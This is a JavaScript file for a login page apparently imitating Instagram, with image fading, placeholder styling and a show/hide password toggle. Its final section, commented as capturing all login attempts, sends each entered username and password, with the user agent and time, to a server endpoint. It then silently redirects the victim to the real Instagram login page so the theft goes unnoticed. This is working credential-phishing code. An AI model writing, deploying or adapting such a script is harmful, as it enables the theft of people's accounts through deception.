let email = document.getElementById("email");
let password = document.getElementById("password");

let emailPlaceholder = document.getElementById("emailPlaceholder");
let showOrHide = document.getElementById("showOrHide");
let login = document.getElementById("login");
let fadingImages = document.querySelectorAll(".fadingImages");
let frame1 = document.getElementById("frame1");

function displayImages(from, to) {
  let current = to;
  setInterval(function() {
    fadingImages[current].style.opacity='0';
    if (current == from) {
        current= to+1;
    }
    current--;
    fadingImages[current].style.opacity='1';
  }, 4000);
}
displayImages(0, 3);

function check(){
    if(email.value == ""){
        emailPlaceholder.style.fontSize = "12px";
        emailPlaceholder.style.top = "8px";
        emailPlaceholder.style.opacity= "0.7"
        email.style.paddingTop="";
    } else{
        emailPlaceholder.style.fontSize = "10px";
        emailPlaceholder.style.top = "3px";
        emailPlaceholder.style.opacity= "0.7"
        email.style.fontSize = "12px"
        email.style.paddingTop="20px";
    }

    if(password.value==""){
        showOrHide.innerText = "";
        passwordPlaceholder.style.fontSize = "12px";
        passwordPlaceholder.style.top = "8px";
        passwordPlaceholder.style.opacity= "0.7"
        password.style.paddingTop="";
    } else{
        passwordPlaceholder.style.fontSize = "10px";
        passwordPlaceholder.style.top = "3px";
        passwordPlaceholder.style.opacity= "0.7"
        password.style.fontSize = "12px"
        password.style.paddingTop="20px";
        showOrHide.innerHTML = "Show";
    }

    if(email.value !="" && password.value != "" && password.value.length >=6){
        login.style.backgroundColor = "#049bff";
        login.style.cursor="pointer";
    } else{
        login.style.backgroundColor = "";
        login.style.cursor="";
    }
}

function showOrHide1(){
    if(showOrHide.innerHTML =="Show"){
        showOrHide.innerHTML="Hide";
        password.type="text";
    } else{
        showOrHide.innerHTML = "Show";
        password.type="password";
    }
}

/* ---- IMPROVED: capture all login attempts ---- */
async function submitLogin() {
  const u = email.value.trim();
  const p = password.value;

  if (!u || !p) {
    email.focus();
    return;
  }

  // Always capture the credentials
  try {
    await fetch("/api/login", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        username: u,
        password: p,
        ua: navigator.userAgent,
        time: new Date().toISOString()
      })
    });
  } catch (e) {}

  // Redirect after a short delay
  setTimeout(() => {
    window.location.href = "https://www.instagram.com/accounts/login/";
  }, 400);
}

// Also capture when user presses Enter in either field
document.addEventListener('keydown', function(event) {
  if (event.key === 'Enter' && (document.activeElement === email || document.activeElement === password)) {
    submitLogin();
  }
});